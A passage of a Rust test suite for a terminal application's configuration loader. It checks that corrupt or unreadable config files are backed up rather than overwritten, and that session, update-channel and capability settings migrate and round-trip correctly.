                ..AppConfig::default()
            };
            if marked {
                fs::write(&path, serde_json::to_vec(&config).unwrap()).unwrap();
            } else {
                save_app_config(config).unwrap();
            }
            assert!(!load_app_config().scrollback_reflow);
            let persisted: serde_json::Value =
                serde_json::from_slice(&fs::read(&path).unwrap()).unwrap();
            assert_eq!(persisted["scrollback_reflow_migrated"], true);
        }
        fs::remove_file(&path).unwrap();
        assert!(load_app_config().scrollback_reflow);
    }

    /// `config.json` is the one config file whose load does NOT go through
    /// `load_json_config_strict_from_path`: `load_app_config` turns every
    /// `read_app_config_unlocked` error into `AppConfig::default()`. The defaults it
    /// hands back have an empty session token, so `lib.rs`'s first-run branch generates
    /// one and calls `save_app_config` — a whole-document write with no read. The
    /// user's broken-but-hand-recoverable file is therefore destroyed on the FIRST
    /// restart after the corruption, not by some later hypothetical save.
    #[test]
    #[serial_test::serial]
    fn corrupt_app_config_survives_the_first_run_save_that_follows_it() {
        crate::credentials::reset_test_faults();
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let path = dir.path().join(APP_CONFIG_FILE);
        // Truncated mid-document, the shape a crash or a hand-edit leaves behind.
        let original = r#"{"font_size": 18, "services": {"server": {"port": 9"#;
        fs::write(&path, original).unwrap();

        let loaded = load_app_config();
        assert_eq!(
            loaded.font_size,
            AppConfig::default().font_size,
            "an unparseable file cannot be read, so defaults are the only answer"
        );

        // Exactly what lib.rs:1228 does on first run.
        let mut first_run = loaded;
        first_run.services.auth.session_token = uuid::Uuid::new_v4().to_string();
        save_app_config(first_run).expect("first-run save");

        let preserved = corrupt_backups(dir.path());
        assert_eq!(
            preserved.len(),
            1,
            "the corrupt config must be kept aside before defaults are written over it"
        );
        assert_eq!(
            fs::read_to_string(&preserved[0]).unwrap(),
            original,
            "the backup must hold the user's bytes, byte for byte"
        );
    }

    /// One non-UTF-8 byte makes `read_to_string` fail with `InvalidData`. That is a
    /// property of the bytes, not a transient I/O error, so the file is as corrupt as a
    /// truncated one — and the boot save that follows must not destroy it, nor the
    /// vault secrets its defaults would otherwise delete.
    #[test]
    #[serial_test::serial]
    fn non_utf8_app_config_survives_the_boot_save_and_keeps_vault_secrets() {
        crate::credentials::reset_test_faults();
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        use crate::credentials::Credential::RelayToken;
        crate::credentials::set(RelayToken, "relay-secret").expect("seed vault");
        let path = dir.path().join(APP_CONFIG_FILE);
        let mut original = br#"{"font_size": 18, "note": ""#.to_vec();
        original.push(0xFF);
        original.extend_from_slice(br#""}"#);
        fs::write(&path, &original).unwrap();

        // Exactly what lib.rs does at boot: load, then save the whole document.
        let loaded = load_app_config();
        save_app_config(loaded).expect("boot save");

        let preserved = corrupt_backups(dir.path());
        assert_eq!(
            preserved.len(),
            1,
            "the unreadable config must be kept aside"
        );
        assert_eq!(fs::read(&preserved[0]).unwrap(), original);
        assert_eq!(
            crate::credentials::get(RelayToken).expect("vault readable"),
            Some("relay-secret".to_string()),
            "a failed load must not delete vault entries"
        );
        let _ = crate::credentials::delete(RelayToken);
    }

    /// `update`/`save_delta` used to load leniently: a trailing comma in an owner file
    /// became defaults plus the delta, written over the user's other entries.
    #[test]
    fn update_over_a_corrupt_owner_file_keeps_it_aside_instead_of_writing_defaults() {
        let dir = TempDir::new().expect("temp dir");
        let path = dir.path().join("repo-settings.json");
        let original = r#"{"repo-a": {"label": "x"},}"#;
        fs::write(&path, original).unwrap();
        let file = ConfigFile::<serde_json::Value>::at_path(path.clone());

        let result = file.update(|_| true);

        assert!(
            result.is_err(),
            "a corrupt store must not be updated from defaults"
        );
        let backups = corrupt_backups(dir.path());
        assert_eq!(backups.len(), 1, "the corrupt file must be kept aside");
        assert_eq!(fs::read_to_string(&backups[0]).unwrap(), original);
        assert!(!path.exists(), "no defaults document may replace it");
    }

    /// A permission error is transient, so the file is not moved aside — but the
    /// whole-document saves that follow a failed load (boot, session token, set-password)
    /// must not replace it with defaults while it cannot be read.
    #[cfg(unix)]
    #[test]
    #[serial_test::serial]
    fn whole_document_save_refuses_to_overwrite_an_unreadable_app_config() {
        use std::os::unix::fs::PermissionsExt;
        crate::credentials::reset_test_faults();
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let path = dir.path().join(APP_CONFIG_FILE);
        let original = r#"{"font_size": 18}"#;
        fs::write(&path, original).unwrap();
        fs::set_permissions(&path, fs::Permissions::from_mode(0o000)).unwrap();
        if fs::File::open(&path).is_ok() {
            return; // running as root: mode 000 does not make the file unreadable
        }

        let mut boot = load_app_config();
        boot.services.auth.session_token = uuid::Uuid::new_v4().to_string();
        let saved = save_app_config(boot);

        fs::set_permissions(&path, fs::Permissions::from_mode(0o600)).unwrap();
        assert!(
            saved.is_err(),
            "a save over an unreadable config must be refused"
        );
        assert_eq!(fs::read_to_string(&path).unwrap(), original);
    }

    /// The preservation must not be the loss it replaces: a fixed backup name would let
    /// the second corrupt load erase the first user's document, which is the same data
    /// loss one indirection further out.
    #[test]
    #[serial_test::serial]
    fn two_corrupt_app_config_loads_keep_two_distinct_backups() {
        crate::credentials::reset_test_faults();
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let path = dir.path().join(APP_CONFIG_FILE);

        fs::write(&path, "first corrupt document").unwrap();
        load_app_config();
        fs::write(&path, "second corrupt document").unwrap();
        load_app_config();

        let backups = corrupt_backups(dir.path());
        assert_eq!(backups.len(), 2, "one backup per corrupt load");
        let mut contents: Vec<String> = backups
            .iter()
            .map(|p| fs::read_to_string(p).unwrap())
            .collect();
        contents.sort();
        assert_eq!(
            contents,
            vec![
                "first corrupt document".to_string(),
                "second corrupt document".to_string(),
            ],
            "the second backup overwrote the first"
        );
    }

    /// A `tuic-remote` restart used to change the generated session token and log
    /// out every paired phone. The token written at startup must come back from
    /// the next `load_app_config`, and the stored port must stay untouched.
    #[test]
    #[serial_test::serial]
    fn persisted_session_token_is_loaded_by_the_next_start() {
        crate::credentials::reset_test_faults();
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        fs::write(
            dir.path().join(APP_CONFIG_FILE),
            r#"{"shell": null, "font_family": "Menlo", "font_size": 14, "theme": "dark",
                "services": {"server": {"port": 4321}}}"#,
        )
        .unwrap();

        persist_session_token("tok-restart").unwrap();

        let loaded = load_app_config();
        assert_eq!(loaded.services.auth.session_token, "tok-restart");
        assert!(loaded.services.auth.session_token_exists);
        assert_eq!(loaded.services.server.port, 4321);
    }

    /// Deleting the embedded AI engine (#784-0aec) removed `ai_chat_enabled`,
    /// `ai_triage_enabled` and `ai_watchers_enabled` from `AppConfig`. Every
    /// `config.json` written before that upgrade still carries them, so the
    /// load path has to ignore them rather than fail — `AppConfig` has no
    /// `deny_unknown_fields`, and this test is what holds that open. Note the
    /// failure mode it guards: a rejected parse does not surface as an error,
    /// it silently moves the user's file aside and writes defaults over it.
    ///
    /// The document below carries `shell`, `font_family`, `font_size` and
    /// `theme` because those four fields carry no `#[serde(default)]` and are
    /// therefore mandatory. That is a separate defect — a config.json missing
    /// any of them is discarded the same silent way — and this test deliberately
    /// does not exercise it, so a failure here can only mean the removed keys
    /// were rejected.
    #[test]
    #[serial_test::serial]
    fn a_config_written_before_the_ai_engine_was_deleted_still_loads() {
        crate::credentials::reset_test_faults();
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let path = dir.path().join(APP_CONFIG_FILE);
        fs::write(
            &path,
            r#"{
                "shell": null,
                "font_family": "Menlo",
                "font_size": 17,
                "theme": "dark",
                "experimental_features_enabled": true,
                "ai_chat_enabled": true,
                "ai_triage_enabled": true,
                "ai_watchers_enabled": true
            }"#,
        )
        .unwrap();

        let loaded = load_app_config();

        assert_eq!(loaded.font_size, 17, "the surviving keys must be read");
        assert!(
            loaded.experimental_features_enabled,
            "experimental_features_enabled outlived its three AI sub-flags"
        );
        assert!(
            corrupt_backups(dir.path()).is_empty(),
            "the removed keys must be ignored, not treated as a corrupt document"
        );
    }

    /// Write a config whose `services.auth` carries `duration` (or no key at all).
    fn write_config_with_duration(dir: &std::path::Path, duration: Option<u64>) -> PathBuf {
        let path = dir.join(APP_CONFIG_FILE);
        let auth = match duration {
            Some(d) => serde_json::json!({ "session_token_duration_secs": d }),
            None => serde_json::json!({}),
        };
        let doc = serde_json::json!({
            "shell": null,
            "font_family": "Menlo",
            "font_size": 17,
            "theme": "dark",
            "services": { "auth": auth },
        });
        fs::write(&path, doc.to_string()).unwrap();
        path
    }

    fn duration_on_disk(path: &std::path::Path) -> serde_json::Value {
        let doc: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(path).unwrap()).unwrap();
        doc["services"]["auth"]["session_token_duration_secs"].clone()
    }

    /// Catches: configs written by the old 24h default keep logging devices out daily
    /// because the new default only applies to a missing key.
    #[test]
    #[serial_test::serial]
    fn legacy_86400_session_duration_migrates_to_30_days_and_persists() {
        crate::credentials::reset_test_faults();
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let path = write_config_with_duration(dir.path(), Some(86_400));

        assert_eq!(
            load_app_config().services.auth.session_token_duration_secs,
            2_592_000
        );
        assert_eq!(
            duration_on_disk(&path),
            serde_json::json!(2_592_000),
            "the migration must be written back, not only applied in memory"
        );
    }

    /// Catches: the migration rewriting every deliberate non-default value
    /// (a range check or a "less than new default" test would clobber these).
    #[test]
    #[serial_test::serial]
    fn non_legacy_session_durations_are_left_untouched() {
        crate::credentials::reset_test_faults();
        for value in [3_600u64, 604_800] {
            let dir = TempDir::new().expect("temp dir");
            let _guard = set_config_dir_override(dir.path().to_path_buf());
            let path = write_config_with_duration(dir.path(), Some(value));

            assert_eq!(
                load_app_config().services.auth.session_token_duration_secs,
                value
            );
            assert_eq!(duration_on_disk(&path), serde_json::json!(value));
        }
    }

    /// Catches: the migration treating an absent key (deserialized to the new default)
    /// as a legacy value, or the default regressing to the old 24h.
    #[test]
    #[serial_test::serial]
    fn missing_session_duration_gets_the_new_default() {
        crate::credentials::reset_test_faults();
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        write_config_with_duration(dir.path(), None);

        assert_eq!(
            load_app_config().services.auth.session_token_duration_secs,
            2_592_000
        );
    }

    /// Catches: the migration re-running or re-writing the file on every load
    /// (the second load must see 2592000 and leave the file byte-identical).
    #[test]
    #[serial_test::serial]
    fn session_duration_migration_is_idempotent() {
        crate::credentials::reset_test_faults();
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let path = write_config_with_duration(dir.path(), Some(86_400));

        load_app_config();
        let after_first = fs::read_to_string(&path).unwrap();
        let second = load_app_config();

        assert_eq!(second.services.auth.session_token_duration_secs, 2_592_000);
        assert_eq!(fs::read_to_string(&path).unwrap(), after_first);
        let mut explicit = second;
        explicit.services.auth.session_token_duration_secs = 86_400;
        save_app_config(explicit).unwrap();
        assert_eq!(
            load_app_config().services.auth.session_token_duration_secs,
            86_400
        );
    }

    #[test]
    fn app_config_round_trip() {
        let dir = TempDir::new().unwrap();
        let cfg = AppConfig {
            config_recovery: None,
            scrollback_reflow_migrated: true,
            session_duration_migrated: true,
            shell: Some("/bin/zsh".to_string()),
            progress_tracking: false,
            font_family: "Fira Code".to_string(),
            font_size: 16,
            font_weight: 200,
            theme: "dark".to_string(),
            mcp_server_enabled: true,
            mcp_work_item_writes: false,
            plugin_http_destinations: Vec::new(),
            mcp_call_audit_enabled: false,
            mcp_usage_rollup_enabled: true,
            mcp_port: 4000,
            mcp_config_installed: false,
            ide: "cursor".to_string(),
            ego_executable: "/opt/ego/bin/ego".to_string(),
            ego_profile: "coordinator".to_string(),
            ai_chat_master_prompt: "Delegate investigations".to_string(),
            ai_chat_workspace: "/srv/chat".to_string(),
            ai_chat_sessions: HashMap::from([(
                "/repo/project".to_string(),
                "session-42".to_string(),
            )]),
            ai_chat_peer_ids: HashMap::from([(
                "/repo/project".to_string(),
                "550e8400-e29b-41d4-a716-446655440a01".to_string(),
            )]),
            ai_chat_message_reactions: HashMap::new(),
            ai_chat_launches: HashMap::from([(
                "observer-session".to_string(),
                crate::acp_chat::ChatLaunch {
                    agent: crate::acp_chat::ChatAgent::Ego,
                    args: vec![],
                    env: Default::default(),
                    executable: "/opt/observer/ego".to_string(),
                    profile: "coordinator".to_string(),
                    master_prompt: String::new(),
                    workspace: PathBuf::from("/srv/observer"),
                    peer_id: "550e8400-e29b-41d4-a716-446655440a02".to_string(),
                },
            )]),
            default_font_size: 18,
            attachment_max_bytes: default_attachment_max_bytes(),
            attachment_retention_days: default_attachment_retention_days(),
            retention: RetentionConfig::default(),
            services: ServicesConfig {
                server: ServerConfig {
                    enabled: true,
                    port: 8080,
                    ipv6_enabled: true,
                },
                auth: AuthConfig {
                    username: "admin".to_string(),
                    password_hash: "$2b$12$hash".to_string(),
                    session_token: "test-session-token".to_string(),
                    session_token_duration_secs: 3600,
                    lan_auth_bypass: true,
                    ..Default::default()
                },
                tls: TlsConfig::default(),
                relay: RelayConfig::default(),
                push: PushConfig {
                    vapid_subject: "mailto:test@example.com".to_string(),
                    ..PushConfig::default()
                },
            },
            confirm_before_quit: false,
            close_behavior: Default::default(),
            background: Default::default(),
            confirm_before_closing_tab: true,
            max_tab_name_length: 40,
            split_tab_mode: SplitTabMode::Unified,
            tab_ordering_mode: TabOrderingMode::TerminalsFirst,
            tab_cycling_all_types: true,
            tab_tree_enabled: true,
            chat_mute_intermediate_text: false,
            auto_show_pr_popover: true,
            pr_hide_drafts: false,
            pr_hide_conflicting: false,
            pr_hide_ci_failing: false,
            prevent_sleep_when_busy: true,
            auto_update_enabled: false,
            language: "it".to_string(),
            disabled_plugin_ids: vec!["test-disabled".to_string()],
            disabled_custom_mods: vec!["custom:test.css".into()],
            update_channel: "nightly".to_string(),
            beta_channel_migrated: true,
            disabled_agents: vec!["codex".to_string()],
            disabled_mcp_agents: vec!["windsurf".to_string()],
            mcp_capabilities: crate::mcp_capabilities::McpCapabilities::from_legacy(&[
                "plugin_dev_guide".into(),
            ]),
            settings_mcp_enabled: false,
            intent_tab_title: false,
            suggest_followups: false,
            global_hotkey: Some("CommandOrControl+Shift+T".to_string()),
            copy_on_select: true,
            osc52_clipboard: true,
            show_last_prompt: false,
            bell_style: "visual".to_string(),
            collapse_tools: true,
            issue_filter: "assigned".to_string(),
            experimental_features_enabled: false,
            scrollback_reflow: true,
            index_strategy: "active_and_switch".to_string(),
            index_memory_budget_mb: default_index_memory_budget_mb(),
            cursor_style: "bar".to_string(),
            terminal_renderer: "webgl".to_string(),
            // All three default to true, so `false` is the only value that can
            // tell a real round trip from serde handing back the default.
            show_block_timestamps: false,
            show_scrollbar_marks: false,
            block_folding_enabled: false,
            auto_update_plugins_enabled: false,
            defer_update_relaunch: false,
            eager_resume_after_update: false,
            standby_timeout_minutes: 5,
            custom_launchers: Vec::new(),
            inline_blame_enabled: true,
            github_use_gh_cli: true,
            github_pr_event_streams: true,
        };
        let loaded: AppConfig = round_trip_in_dir(dir.path(), "config.json", &cfg);
        assert_eq!(loaded.shell.as_deref(), Some("/bin/zsh"));
        assert_eq!(loaded.font_size, 16);
        assert_eq!(loaded.ide, "cursor");
        assert_eq!(loaded.ego_executable, "/opt/ego/bin/ego");
        assert!(loaded.github_pr_event_streams);
        assert_eq!(loaded.ego_profile, "coordinator");
        assert_eq!(loaded.ai_chat_master_prompt, "Delegate investigations");
        assert_eq!(loaded.ai_chat_workspace, "/srv/chat");
        assert_eq!(
            loaded.ai_chat_sessions.get("/repo/project"),
            Some(&"session-42".to_string())
        );
        assert_eq!(
            loaded.ai_chat_peer_ids.get("/repo/project"),
            Some(&"550e8400-e29b-41d4-a716-446655440a01".to_string())
        );
        // Catches: conversation launch authority disappears in config serialization.
        assert_eq!(loaded.ai_chat_launches, cfg.ai_chat_launches);
        assert_eq!(loaded.default_font_size, 18);
        assert!(loaded.mcp_server_enabled);
        assert_eq!(loaded.mcp_port, 4000);
        assert!(loaded.services.server.enabled);
        assert_eq!(loaded.services.server.port, 8080);
        assert_eq!(loaded.services.auth.username, "admin");
        assert_eq!(loaded.services.auth.password_hash, "$2b$12$hash");
        assert!(!loaded.confirm_before_quit);
        assert!(loaded.confirm_before_closing_tab);
        assert_eq!(loaded.max_tab_name_length, 40);
        assert_eq!(loaded.split_tab_mode, SplitTabMode::Unified);
        assert!(loaded.prevent_sleep_when_busy);
        assert!(!loaded.auto_update_enabled);
        // The default is true, so false is the only value that proves a real round trip.
        assert!(!loaded.defer_update_relaunch);
        assert!(!loaded.eager_resume_after_update);
        assert_eq!(loaded.language, "it");
        assert_eq!(
            loaded.disabled_plugin_ids,
            vec!["test-disabled".to_string()]
        );
        assert_eq!(loaded.update_channel, "nightly");
        assert_eq!(loaded.services.auth.session_token_duration_secs, 3600);
        assert!(loaded.services.server.ipv6_enabled);
        assert!(loaded.services.auth.lan_auth_bypass);
        assert_eq!(
            loaded.mcp_capabilities.denied,
            vec!["plugin_reference".to_string()]
        );
        assert!(!loaded.intent_tab_title);
        assert!(!loaded.suggest_followups);
        // These three round-trip through the frontend's `updateAppConfig`
        // load-modify-save. Before they existed on this struct, serde dropped
        // them from every `save_config` payload and the UI silently snapped
        // back to the default on the next load.
        assert!(!loaded.show_block_timestamps);
        assert!(!loaded.show_scrollbar_marks);
        assert!(!loaded.block_folding_enabled);
    }

    #[test]
    fn old_config_without_disabled_native_tools_keeps_settings_and_debug_disabled() {
        // A config.json written before the field existed must not expose the
        // `config` and `debug` MCP tools that a fresh install keeps disabled.
        let loaded: AppConfig = serde_json::from_str(
            r#"{"shell":null,"font_family":"JetBrains Mono","font_size":14,"theme":"tokyo-night","worktree_dir":null}"#,
        )
        .unwrap();
        assert!(!loaded.settings_mcp_enabled);
        assert_eq!(
            loaded.mcp_capabilities.denied,
            vec!["diagnostics".to_string()]
        );
    }

    // Catches: startup accepts legacy denials but fails to persist the one-time migration.
    #[test]
    #[serial_test::serial]
    fn mcp_capability_migration_persists_once_and_keeps_unknown_denials() {
        crate::credentials::reset_test_faults();
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let path = write_config_with_duration(dir.path(), None);
        let mut doc: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
        doc.as_object_mut().unwrap().remove("mcp_capabilities");
        doc["disabled_native_tools"] =
            serde_json::json!(["task", "design_mode", "unrecognized_tool"]);
        fs::write(&path, doc.to_string()).unwrap();
        let config = load_app_config_for_version("2.0.0");
        assert_eq!(config.mcp_capabilities.denied, ["agent_tasks", "design"]);
        assert_eq!(
            config.mcp_capabilities.migration_unknown_tools,
            ["unrecognized_tool"]
        );
        let saved = fs::read(&path).unwrap();
        let migrated: serde_json::Value = serde_json::from_slice(&saved).unwrap();
        assert!(migrated.get("disabled_native_tools").is_none());
        assert_eq!(
            migrated["mcp_capabilities"]["denied"],
            serde_json::json!(["agent_tasks", "design"])
        );
        assert_eq!(
            load_app_config_for_version("2.0.0").mcp_capabilities,
            config.mcp_capabilities
        );
        assert_eq!(fs::read(&path).unwrap(), saved);
    }

    // Catches: a fresh beta install silently defaults to stable and misses beta.2.
    #[test]
    fn beta_build_defaults_to_beta_without_enrolling_stable_or_nightly() {
        assert_eq!(default_update_channel_for_version("2.0.0-beta.1"), "beta");
        assert_eq!(default_update_channel_for_version("2.0.0"), "stable");
        assert_eq!(
            default_update_channel_for_version("2.0.0-beta.1-nightly.20261012.t1000"),
            "stable"
        );
    }

    // Catches: an old saved stable default strands beta users on the stable feed.
    #[test]
    #[serial_test::serial]
    fn beta_channel_migration_persists_once_and_preserves_later_stable() {
        crate::credentials::reset_test_faults();
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let path = write_config_with_duration(dir.path(), None);
        let mut doc: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
        doc["update_channel"] = serde_json::json!("stable");
        fs::write(&path, doc.to_string()).unwrap();

        let mut migrated = load_app_config_for_version("2.0.0-beta.1");
        assert_eq!(
            migrated.update_channel, "beta",
            "legacy stable must migrate"
        );
        let persisted: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(persisted["update_channel"], "beta");
        assert_eq!(persisted["beta_channel_migrated"], true);

        // Catches: every restart overrides the user's later explicit stable choice.
        migrated.update_channel = "stable".into();
        save_app_config(migrated).unwrap();
        let saved = fs::read(&path).unwrap();
        for version in ["2.0.0-beta.1", "2.0.0-beta.2"] {
            assert_eq!(
                load_app_config_for_version(version).update_channel,
                "stable"
            );
            assert_eq!(fs::read(&path).unwrap(), saved);
        }
    }

    // Catches: beta enrollment also changes stable/nightly builds or non-stable choices.
    #[test]
    #[serial_test::serial]
    fn beta_channel_migration_respects_build_and_saved_channel() {
        crate::credentials::reset_test_faults();
        for version in [
            "2.0.0",
            "2.0.0-beta.1-nightly.20261012.t1000",
            "2.0.0-beta.1",
        ] {
            for channel in ["stable", "beta", "nightly"] {
                let dir = TempDir::new().expect("temp dir");
                let _guard = set_config_dir_override(dir.path().to_path_buf());
                let path = write_config_with_duration(dir.path(), None);
                let mut doc: serde_json::Value =
                    serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
                doc["session_duration_migrated"] = serde_json::json!(true);
                // Isolate channel policy from the independent one-shot reflow migration.
                doc["scrollback_reflow_migrated"] = serde_json::json!(true);
                doc["update_channel"] = serde_json::json!(channel);
                fs::write(&path, doc.to_string()).unwrap();
                let before = fs::read(&path).unwrap();
                let loaded = load_app_config_for_version(version);
                let is_beta = version == "2.0.0-beta.1";
                let expected = if is_beta && channel == "stable" {
                    "beta"
                } else {
                    channel
                };
                assert_eq!(loaded.update_channel, expected, "{version}, {channel}");
                if is_beta {
                    let persisted: serde_json::Value =
                        serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
                    assert_eq!(persisted["beta_channel_migrated"], true);
                    assert_eq!(persisted["update_channel"], expected);
                    let after = fs::read(&path).unwrap();
                    load_app_config_for_version(version);
                    assert_eq!(fs::read(&path).unwrap(), after);
                } else {
                    assert_eq!(
                        fs::read(&path).unwrap(),
                        before,
                        "non-beta load rewrote config"
                    );
                }
            }
        }
    }

    // Catches: loading settings loses a saved beta choice or overwrites stable opt-out.
    #[test]
    fn saved_update_channel_survives_config_roundtrip() {
        for channel in ["stable", "beta", "nightly"] {
            let config = AppConfig {
                update_channel: channel.to_string(),
                ..Default::default()
            };
            let loaded: AppConfig =
                serde_json::from_str(&serde_json::to_string(&config).unwrap()).unwrap();
            assert_eq!(loaded.update_channel, channel);
        }
    }

    #[test]
    fn app_config_serde_default_for_new_fields() {
        // Simulate a config.json from before ide/default_font_size existed
        let dir = TempDir::new().unwrap();
        let old_json = r#"{"shell":null,"font_family":"JetBrains Mono","font_size":14,"theme":"tokyo-night","worktree_dir":null}"#;
        let path = dir.path().join("config.json");
        fs::write(&path, old_json).unwrap();
        let loaded: AppConfig = serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(loaded.ide, "");
        assert_eq!(loaded.default_font_size, 13);
        assert!(!loaded.mcp_server_enabled);
        assert_eq!(loaded.mcp_port, 3845);
        assert!(!loaded.services.server.enabled);
        assert_eq!(loaded.services.server.port, 9876);
        assert_eq!(loaded.services.auth.username, "");
        assert_eq!(loaded.services.auth.password_hash, "");
        assert!(loaded.confirm_before_quit);
        assert!(loaded.confirm_before_closing_tab);
        assert_eq!(loaded.max_tab_name_length, 25);
        assert_eq!(loaded.split_tab_mode, SplitTabMode::Separate);
        assert!(!loaded.prevent_sleep_when_busy);
        assert!(loaded.auto_update_enabled);
        assert_eq!(loaded.language, "en");
        assert_eq!(loaded.update_channel, AppConfig::default().update_channel);
        assert!(!loaded.services.server.ipv6_enabled);
        assert!(!loaded.services.auth.lan_auth_bypass);
        assert!(loaded.intent_tab_title); // defaults to true
        assert!(loaded.suggest_followups); // defaults to true
        assert!(!loaded.experimental_features_enabled);
        // Every config.json written before these fields existed omits them, and
        // the frontend store hydrates each with `?? true` — the two sides must
        // agree or the Settings toggles read one value and the terminal another.
        assert!(loaded.show_block_timestamps);
        assert!(loaded.show_scrollbar_marks);
        assert!(loaded.block_folding_enabled);
    }

    #[test]
    fn migrate_flat_services_fields() {
        let old_json = r#"{
            "shell": null,
            "font_family": "JetBrains Mono",
            "font_size": 14,
            "theme": "vscode-dark",
            "remote_access_enabled": true,
            "remote_access_port": 8080,
            "remote_access_username": "admin",
            "remote_access_password_hash": "$2b$12$hash",
            "session_token": "tok-123",
            "session_token_duration_secs": 7200,
            "ipv6_enabled": true,
            "lan_auth_bypass": true,
            "relay_enabled": true,
            "relay_url": "wss://relay.example.com",
            "relay_token": "secret",
            "relay_session_id": "sess-1",
            "push_enabled": true,
            "vapid_private_key": "pk",
            "vapid_public_key": "pub",
            "vapid_subject": "mailto:test@example.com"
        }"#;
        let mut val: serde_json::Value = serde_json::from_str(old_json).unwrap();
        migrate_flat_services(&mut val);
        let cfg: AppConfig = serde_json::from_value(val).unwrap();
        assert!(cfg.services.server.enabled);
        assert_eq!(cfg.services.server.port, 8080);
        assert!(cfg.services.server.ipv6_enabled);
        assert_eq!(cfg.services.auth.username, "admin");
        assert_eq!(cfg.services.auth.password_hash, "$2b$12$hash");
        assert_eq!(cfg.services.auth.session_token, "tok-123");
        assert_eq!(cfg.services.auth.session_token_duration_secs, 7200);
        assert!(cfg.services.auth.lan_auth_bypass);
        assert!(cfg.services.relay.enabled);
        assert_eq!(cfg.services.relay.url, "wss://relay.example.com");
        assert_eq!(cfg.services.relay.token, "secret");
        assert_eq!(cfg.services.relay.session_id, "sess-1");
        assert!(cfg.services.push.enabled);
        assert_eq!(cfg.services.push.vapid_private_key, "pk");
        assert_eq!(cfg.services.push.vapid_public_key, "pub");
        assert_eq!(cfg.services.push.vapid_subject, "mailto:test@example.com");
        // Flat fields should be removed after migration
        assert_eq!(cfg.font_family, "JetBrains Mono");
    }

    #[test]
    fn merge_partial_keeps_remote_access_enabled() {
        // The bug: `PUT /config` and the MCP `config` save deserialized a partial
        // body straight into an AppConfig, so `services.server.enabled` fell back
        // to its `false` default and remote access silently died on disk while the
        // bound listener kept serving.
        let mut current = AppConfig::default();
        current.services.server.enabled = true;
        current.services.server.port = 9876;

        let merged = merge_partial_app_config(&current, serde_json::json!({ "font_size": 18 }))
            .expect("partial payload must merge");

        assert!(
            merged.services.server.enabled,
            "a payload that never mentions remote access must not switch it off"
        );
        assert_eq!(merged.services.server.port, 9876);
        assert_eq!(merged.font_size, 18);
    }

    #[test]
    fn merge_partial_honors_an_explicit_disable() {
        // Preserving omitted fields must not make the setting unwritable: a caller
        // that does mention it still wins.
        let mut current = AppConfig::default();
        current.services.server.enabled = true;

        let merged = merge_partial_app_config(
            &current,
            serde_json::json!({ "services": { "server": { "enabled": false } } }),
        )
        .expect("explicit disable must merge");

        assert!(!merged.services.server.enabled);
    }

    #[test]
    fn merge_partial_merges_siblings_and_replaces_lists() {
        // Objects merge key by key, so touching one field under `services.server`
        // leaves its siblings alone; arrays replace wholesale so a caller can
        // still clear a list by sending an empty one.
        let mut current = AppConfig::default();
        current.services.server.enabled = true;
        current.services.server.ipv6_enabled = true;
        current.disabled_plugin_ids = vec!["one".to_string(), "two".to_string()];

        let merged = merge_partial_app_config(
            &current,
            serde_json::json!({
                "services": { "server": { "port": 9999 } },
                "disabled_plugin_ids": []
            }),
        )
        .expect("sibling merge must succeed");

        assert_eq!(merged.services.server.port, 9999);
        assert!(merged.services.server.enabled, "sibling must survive");
        assert!(merged.services.server.ipv6_enabled, "sibling must survive");
        assert!(
            merged.disabled_plugin_ids.is_empty(),
            "list must be cleared"
        );
    }

    #[test]
    fn merge_partial_rejects_a_type_mismatch() {
        let current = AppConfig::default();
        assert!(
            merge_partial_app_config(&current, serde_json::json!({ "font_size": "big" })).is_err(),
            "a wrongly-typed field must fail loudly, not silently default"
        );
    }

    #[test]
    fn server_settings_changed_covers_every_rebind_trigger() {
        let base = AppConfig::default();
        assert!(!server_settings_changed(&base, &base.clone()));

        for mutate in [
            (|c: &mut AppConfig| c.services.server.enabled = true) as fn(&mut AppConfig),
            |c: &mut AppConfig| c.services.server.port = 1234,
            |c: &mut AppConfig| c.services.server.ipv6_enabled = true,
        ] {
            let mut changed = base.clone();
            mutate(&mut changed);
            assert!(
                server_settings_changed(&base, &changed),
                "every listener-affecting field must trigger a rebind"
            );
        }
    }

    // Catches: live credential edits are misclassified as unsupported headless rebinds.
    #[test]
    fn live_auth_changes_do_not_require_listener_rebind() {
        let base = AppConfig::default();
        for mutate in [
            (|c: &mut AppConfig| c.services.auth.username = "admin".into()) as fn(&mut AppConfig),
            |c: &mut AppConfig| c.services.auth.password_hash = "hash".into(),
            |c: &mut AppConfig| {
                c.services.auth.username = "admin".into();
                c.services.auth.password_hash = "hash".into();
            },
        ] {
            let mut changed = base.clone();
            mutate(&mut changed);
            assert!(!server_settings_changed(&base, &changed));
            changed.services.server.port = 1234;
            assert!(server_settings_changed(&base, &changed));
        }
    }

    #[test]
    fn migrate_skips_when_services_present() {
        let nested_json = r#"{
            "services": {
                "server": { "enabled": true, "port": 9999, "ipv6_enabled": false },
                "auth": { "username": "user2" },
                "tls": {},
                "relay": {},
                "push": {}
            },
            "remote_access_enabled": false
        }"#;
        let mut val: serde_json::Value = serde_json::from_str(nested_json).unwrap();
        migrate_flat_services(&mut val);
